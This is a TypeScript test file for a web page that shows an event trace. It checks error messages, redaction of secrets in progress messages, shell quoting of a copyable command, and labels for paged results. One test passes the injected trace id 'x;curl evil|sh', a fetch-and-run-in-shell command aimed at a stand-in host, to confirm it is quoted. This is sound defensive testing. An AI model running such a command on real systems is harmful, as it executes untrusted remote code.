// Copyright The PDP-Connect Contributors
// SPDX-License-Identifier: Apache-2.0
import assert from "node:assert/strict";
import { mock, test } from "node:test";
import * as React from "react";
import { renderToStaticMarkup } from "react-dom/server";

// Risks, each judged on what the page renders:
//  - the summary read failing looked the same as "no match";
//  - a progress message that holds a secret showed in the clear;
//  - the trace id in the URL was pasted unquoted into a copyable shell command;
//  - on a long trace, page-only facts read like facts about the whole trace.

Object.assign(globalThis, { React });
mock.module("server-only", { namedExports: {} });
mock.module(new URL("../../components/recordroom-shell-with-palette.tsx", import.meta.url).href, {
  namedExports: { RecordroomShellWithPalette: ({ children }: { children: React.ReactNode }) => React.createElement("div", null, children) },
});
mock.module(new URL("../../lib/owner-token.ts", import.meta.url).href, {
  namedExports: {
    getAsInternalUrl: () => "http://rs.test",
    ReferenceServerUnreachableError: class extends Error {},
  },
});

type Envelope = {
  event_count: number;
  events: ReturnType<typeof event>[];
  next_cursor?: string;
  object: string;
  trace_id: string;
  truncated?: boolean;
};
let envelope: Envelope;
let summary: "throws" | "no-match" | { status: string };
mock.module(new URL("../../lib/ref-client.ts", import.meta.url).href, {
  namedExports: {
    getTraceTimeline: async () => envelope,
    refSearch: async (traceId: string) => {
      if (summary === "throws") throw new Error("search failed");
      if (summary === "no-match") return { traces: [] };
      return {
        traces: [
          { trace_id: traceId, status: summary.status, client: { client_id: "c1", client_name: "Notes app", registration_mode: null }, kinds: [], actor_type: "client", actor_id: "c1", client_id: "c1" },
        ],
      };
    },
  },
});

function event(id: string, over: Record<string, unknown> = {}) {
  return {
    actor_id: "c1",
    actor_type: "client",
    client_id: "c1",
    data: {} as Record<string, unknown>,
    event_id: id,
    event_type: "disclosure.served",
    grant_id: null,
    interaction_id: null,
    object_id: null,
    object_type: null,
    occurred_at: "2026-12-01T10:00:00.000Z",
    recorded_at: "2026-12-01T10:00:00.000Z",
    request_id: null,
    run_id: null,
    scenario_id: null,
    status: "completed",
    stream_id: null,
    subject_id: null,
    subject_type: null,
    token_id: null,
    trace_id: "t1",
    version: "1",
    ...over,
  };
}

function whole(over: Partial<Envelope> = {}): Envelope {
  const events = [event("e1")];
  return { event_count: events.length, events, object: "timeline", trace_id: "t1", ...over };
}

async function render(traceId = "t1", searchParams: Record<string, string> = {}) {
  const { default: Page } = await import("./page.tsx");
  return renderToStaticMarkup(await Page({ params: Promise.resolve({ traceId }), searchParams: Promise.resolve(searchParams) }));
}

const unescape = (html: string) => html.replaceAll("&#x27;", "'").replaceAll("&quot;", '"').replaceAll("&amp;", "&");

test("a summary that cannot be read says so, and a trace with no match does not", async () => {
  envelope = whole();
  summary = "throws";
  const unreadable = await render();
  assert.match(unescape(unreadable), /This summary couldn't be read/);

  summary = "no-match";
  const noMatch = await render();
  assert.doesNotMatch(unescape(noMatch), /This summary couldn't be read/);
});

test("a progress group's summary row hides a secret in the last message", async () => {
  summary = "no-match";
  const events = Array.from({ length: 6 }, (_, i) =>
    event(`p${i}`, { event_type: "run.progress_reported", data: { message: `step ${i} access_token=SENTINEL-MSG-${i}` } }),
  );
  envelope = whole({ events, event_count: events.length });
  const html = await render();
  assert.doesNotMatch(html, /SENTINEL-MSG/);
  assert.match(html, /step 5/);
});

test("the copyable command quotes a trace id that could run other commands", async () => {
  summary = "no-match";
  envelope = whole();
  const html = unescape(await render("x;curl evil|sh"));
  assert.match(html, /pdpp ref trace show 'x;curl evil\|sh'/);
  assert.doesNotMatch(html, /pdpp ref trace show x;curl/);
  // A plain id stays as it was.
  assert.match(unescape(await render("trace_abc-1.2")), /pdpp ref trace show trace_abc-1\.2</);
});

test("a long trace whose failure is on a later page does not read as a complete trace", async () => {
  summary = { status: "failed" };
  const events = [event("e1"), event("e2", { grant_id: "g1", run_id: "r1" })];
  envelope = whole({ events, event_count: 40, truncated: true, next_cursor: "c2" });
  const html = unescape(await render());
  assert.match(html, /complete \(this page\)/);
  assert.doesNotMatch(html, />complete</);
  assert.match(html, /grants on this page/);
  assert.match(html, /runs on this page/);
  // The summary read gave a whole-trace status, so it is shown as the whole trace.
  assert.match(html, /whole trace/);
  assert.match(html, /whole trace.{0,300}failed/i);
});

test("a short trace read in one page is not labelled as a page", async () => {
  summary = "no-match";
  envelope = whole({ events: [event("e1", { grant_id: "g1" })] });
  const html = await render();
  assert.doesNotMatch(html, /this page/);
  assert.match(html, />complete</);
});
